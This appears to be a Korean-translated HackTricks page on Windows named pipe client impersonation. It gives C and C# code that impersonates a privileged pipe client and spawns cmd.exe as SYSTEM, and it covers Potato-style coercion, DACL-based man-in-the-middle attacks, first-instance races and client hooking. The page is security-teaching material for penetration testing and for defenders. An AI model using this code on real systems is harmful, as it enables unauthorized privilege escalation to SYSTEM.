# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>명명된 파이프 클라이언트 가장

{{#include ../../banners/hacktricks-training.md}}

명명된 파이프 클라이언트 가장은 명명된 파이프 서버 스레드가 자신에게 연결된 클라이언트의 보안 컨텍스트를 채택할 수 있게 하는 로컬 권한 상승 기법입니다. 실제로 SeImpersonatePrivilege를 사용해 코드를 실행할 수 있는 공격자는 권한이 높은 클라이언트(예: SYSTEM 서비스)가 공격자가 제어하는 파이프에 연결하도록 유도하고, ImpersonateNamedPipeClient를 호출한 다음, 생성된 토큰을 기본 토큰으로 복제하고 클라이언트(대개 NT AUTHORITY\SYSTEM) 권한으로 프로세스를 생성합니다.<sup>[[2]](#references)</sup>

이 페이지에서는 핵심 기법을 중점적으로 다룹니다. SYSTEM이 공격자의 파이프에 연결하도록 유도하는 엔드투엔드 익스플로잇 체인은 아래에 참조된 Potato 계열 페이지를 확인하세요.

## <span class="translation-source-anchor" id="tldr"></span>요약
- 명명된 파이프를 만듭니다: \\.\pipe\<random> 그런 다음 연결을 기다립니다.
- 권한이 높은 구성 요소(spooler/DCOM/EFSRPC 등)가 파이프에 연결되도록 합니다.
- 파이프에서 메시지를 하나 이상 읽은 다음 ImpersonateNamedPipeClient를 호출합니다.
- 현재 스레드에서 가장 토큰을 열고, DuplicateTokenEx(TokenPrimary)로 복제한 다음, CreateProcessWithTokenW/CreateProcessAsUser를 사용해 SYSTEM 프로세스를 생성합니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>요구 사항 및 주요 API
- 호출 프로세스/스레드에 일반적으로 필요한 권한:
  - 연결 클라이언트를 성공적으로 가장하고 CreateProcessWithTokenW를 사용하려면 SeImpersonatePrivilege가 필요합니다.
  - 또는 SYSTEM을 가장한 후 CreateProcessAsUser를 사용할 수 있습니다. 이 경우 SeAssignPrimaryTokenPrivilege와 SeIncreaseQuotaPrivilege가 필요할 수 있으며(SYSTEM을 가장하면 해당 권한이 충족됩니다).
- 사용되는 핵심 API:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile(가장 전에 메시지를 하나 이상 읽어야 함)
  - ImpersonateNamedPipeClient 및 RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW 또는 CreateProcessAsUser
- 가장 수준: 로컬에서 유용한 작업을 수행하려면 클라이언트가 SecurityImpersonation을 허용해야 합니다(많은 로컬 RPC/명명된 파이프 클라이언트의 기본값). 클라이언트는 파이프를 열 때 SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION을 지정하여 가장 수준을 낮출 수 있습니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>최소 Win32 작업 흐름(C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- ImpersonateNamedPipeClient가 ERROR_CANNOT_IMPERSONATE(1368)를 반환하면 먼저 파이프에서 읽었는지, 클라이언트가 가장 수준을 Identification으로 제한하지 않았는지 확인하세요.
- 프로세스 생성에 적합한 기본 토큰을 만들려면 SecurityImpersonation 및 TokenPrimary를 지정해 DuplicateTokenEx를 사용하는 것이 좋습니다.

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET 빠른 예제
.NET에서 NamedPipeServerStream은 RunAsClient를 통해 가장할 수 있습니다. 가장한 뒤 스레드 토큰을 복제하고 프로세스를 생성합니다.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>SYSTEM이 파이프에 연결되도록 유도하는 일반적인 트리거/강제 방법
다음 기법을 사용하면 권한이 높은 서비스가 명명된 파이프에 연결하도록 유도해 해당 서비스로 가장할 수 있습니다:
- Print Spooler RPC 트리거(PrintSpoofer)
- DCOM 활성화/NTLM 리플렉션 변형(RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC 파이프(EfsPotato/SharpEfsPotato)

자세한 사용법과 호환성은 여기에서 확인하세요:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

서비스 트리거를 통해 파이프를 만들고 가장하여 SYSTEM 권한으로 프로세스를 실행하는 전체 예제가 필요하다면 다음을 참조하세요:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>명명된 파이프 IPC 악용 및 MITM(ACL, 최초 인스턴스 경쟁, 클라이언트 후킹)

권한이 높은 서비스와 권한이 낮은 프로세스가 `\\.\pipe\...`를 통해 통신할 때는 파이프를 다른 신뢰할 수 없는 IPC 경계와 마찬가지로 취급하세요. 기존의 서버 측 가장 외에도 취약한 파이프 ACL, 안전하지 않은 생성 플래그, 클라이언트 측 신뢰 결정이 모두 로컬 권한 상승의 발판이 될 수 있습니다.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>먼저 대상 파이프를 열거하세요
- PowerShell에서 파이프를 빠르게 나열하려면 다음을 실행하세요: `Get-ChildItem \\.\pipe\`
- Sysinternals의 `pipelist64.exe`를 사용하면 인스턴스 수와 단일 인스턴스 파이프를 확인하는 데 유용합니다.
- 특히 도우미, 업데이터, 런처, UI 브로커 등 `SYSTEM`으로 실행되는 서비스가 사용하는 이름을 우선적으로 살펴보세요.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>허술한 DACL과 추가 파이프 인스턴스를 이용한 MITM
- 권한이 높은 서버와 통신할 수 있는 프로세스라면 이미 해당 서버의 프로토콜을 퍼징하고 권한이 높은 동작을 탐색할 수 있습니다.<sup>[[7]](#references)</sup>
- 더 주목할 만한 경우는 DACL이 파이프 개체에 `FILE_GENERIC_WRITE`/`GENERIC_WRITE` 권한을 허용하는 경우입니다. 명명된 파이프에서는 이 권한에 `FILE_CREATE_PIPE_INSTANCE`가 암묵적으로 포함되며(`FILE_APPEND_DATA`도 같은 비트를 공유함), 따라서 공격자는 같은 이름으로 다른 서버 인스턴스를 만들 수 있습니다.
- 인스턴스는 FIFO 순서로 연결되므로 공격자가 만든 인스턴스와 정상 인스턴스가 서로 끼어들 수 있습니다. `CreateNamedPipe`로 악성 인스턴스를 만든 다음 같은 파이프 이름을 `CreateFile`로 열고, 실제 클라이언트가 악성 서버 인스턴스에 연결될 때까지 기다리면 됩니다.
- 결과: 원래 서버 프로세스를 장악하지 않고도 권한이 높은 IPC를 관찰, 수정, 중계하거나 동기화를 깨뜨릴 수 있습니다.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>파이프 보안 설명자에 대한 최초 인스턴스 경쟁
- `lpSecurityAttributes`는 파이프 이름의 첫 번째 인스턴스가 생성될 때만 DACL을 정의합니다.<sup>[[4]](#references)[[7]](#references)</sup>
- 권한이 높은 서비스가 늦게 시작되고 `FILE_FLAG_FIRST_PIPE_INSTANCE`를 사용하지 않는다면, 공격자는 허술한 DACL로 파이프 이름을 미리 만든 다음 서비스가 공격자가 선택한 보안 컨텍스트에서 후속 인스턴스를 만들도록 할 수 있습니다.
- 이로 인해 서비스 시작이 경쟁 조건이 됩니다. 첫 번째 인스턴스를 선점한 뒤, 약화된 ACL을 이용해 이후 클라이언트에 연결하거나 중간자 공격을 수행할 수 있습니다.
- 방어자를 위한 완화책이자 공격자가 반드시 검토해야 할 핵심 사항은 `CreateNamedPipe(..., dwOpenMode, ...)`에 `FILE_FLAG_FIRST_PIPE_INSTANCE`가 포함되어 있는지 확인하는 것입니다. 없다면 서비스가 시작되기 전에 파이프를 선점해 만들어 두는 방법을 테스트하세요.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID/서명 검사는 보안 강화책이지 경계가 아닙니다
- 일부 제품은 연결하는 클라이언트의 `GetNamedPipeClientProcessId`, 프로세스 이미지 경로 또는 Authenticode 서명자를 확인해 액세스를 제한하려고 합니다.<sup>[[7]](#references)</sup>
- 하지만 정상 클라이언트에 코드를 주입하기 전까지만 효과가 있습니다. 신뢰된 프로세스 안에 들어가면 서버가 기대하는 PID/이미지/서명 컨텍스트를 그대로 물려받습니다.
- 데스크톱 앱이 여러 프로세스로 분리되어 있다면 `SYSTEM` 서비스 자체를 직접 공격하는 것보다 권한이 낮은 UI/도우미 프로세스에 계측 코드를 삽입하는 편이 더 쉬운 경우가 많습니다.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>I/O 모델에 맞춰 클라이언트 후킹하기
- 동기식 I/O: 시스템 호출에서 버퍼를 사용하기 전에 `NtWriteFile`을 가로채고, 반환된 뒤 `NtReadFile`을 검사하거나 수정합니다.<sup>[[7]](#references)</sup>
- 오버랩 I/O: `NtReadFile`에서 확인한 `OVERLAPPED`/`IoStatusBlock`을 저장한 다음, `GetOverlappedResult`가 완료되거나 관련 대기가 끝난 뒤 버퍼를 검사합니다.
- 완료 포트: `GetQueuedCompletionStatus`는 `NtRemoveIoCompletion`에 도달합니다. 반환된 `ApcContext`는 원래 읽기 작업에 사용된 `OVERLAPPED`를 가리키므로, 이제 데이터가 채워진 버퍼를 찾기 위한 적절한 기준점이 됩니다.
- 완료 루틴(`ReadFileEx`): 완료 콜백은 APC로 전달됩니다. 반환된 데이터를 변조하거나 합성 응답을 삽입하려면 실제 완료 루틴을 후킹하세요. 사용자 지정 삽입을 하려면 인수 하나를 받는 `QueueUserAPC` 디스패처를 사용해 루틴에 필요한 인수 3개를 재구성합니다.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>도구 관련 참고 사항
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)은 주입된 도우미 DLL을 통해 명명된 파이프 트래픽을 프록시하고, Burp와 유사한 편집/재전송 워크플로를 제공합니다.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)는 Frida 기반 접근 방식을 사용하며, 위에서 설명한 비동기/완료 처리 기준점과 함께 `NtReadFile`/`NtWriteFile` 후킹에 중점을 둔 뒤 WebSocket 기반 편집 워크플로로 트래픽을 전달합니다.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>운용 시 고려 사항
- 명명된 파이프는 지연 시간이 짧습니다. 버퍼를 편집하는 동안 오래 멈추면 취약하게 구현된 서비스에서 교착 상태가 발생할 수 있습니다.<sup>[[7]](#references)</sup>
- 오버랩 I/O, 완료 포트 또는 APC를 사용하는 클라이언트에는 단순한 `ReadFile`/`WriteFile` 후킹과 다른 후킹 방식이 필요합니다.
- 신뢰된 클라이언트에 코드를 주입하는 작업은 흔적이 많이 남으므로, 일반적으로 익스플로잇 개발, 프로토콜 리버스 엔지니어링 또는 로컬 실험실 환경의 퍼징에만 사용하는 것이 좋습니다.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>문제 해결 및 주의 사항
- ImpersonateNamedPipeClient를 호출하기 전에 파이프에서 메시지를 하나 이상 읽어야 합니다. 그렇지 않으면 ERROR_CANNOT_IMPERSONATE (1368) 오류가 발생합니다.<sup>[[1]](#references)</sup>
- 클라이언트가 SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION으로 연결하면 서버는 완전히 가장할 수 없습니다. GetTokenInformation(TokenImpersonationLevel)로 토큰의 가장 수준을 확인하세요.<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW를 호출하려면 호출자에게 SeImpersonatePrivilege가 필요합니다. ERROR_PRIVILEGE_NOT_HELD (1314) 오류가 발생하면 SYSTEM으로 가장한 뒤 CreateProcessAsUser를 사용하세요.
- 파이프의 보안을 강화하는 경우 대상 서비스가 연결할 수 있도록 보안 설명자에서 허용해야 합니다. 기본적으로 \\.\pipe 아래의 파이프는 서버의 DACL에 따라 액세스가 허용됩니다.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Windows: ImpersonateNamedPipeClient 설명서](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Windows 명명된 파이프 권한 상승](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: 명명된 파이프 보안 및 액세스 권한](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe 함수](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: 완료 루틴을 사용하는 명명된 파이프 서버](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – Windows 명명된 파이프 프록시 도구](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Windows 명명된 파이프 후킹](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
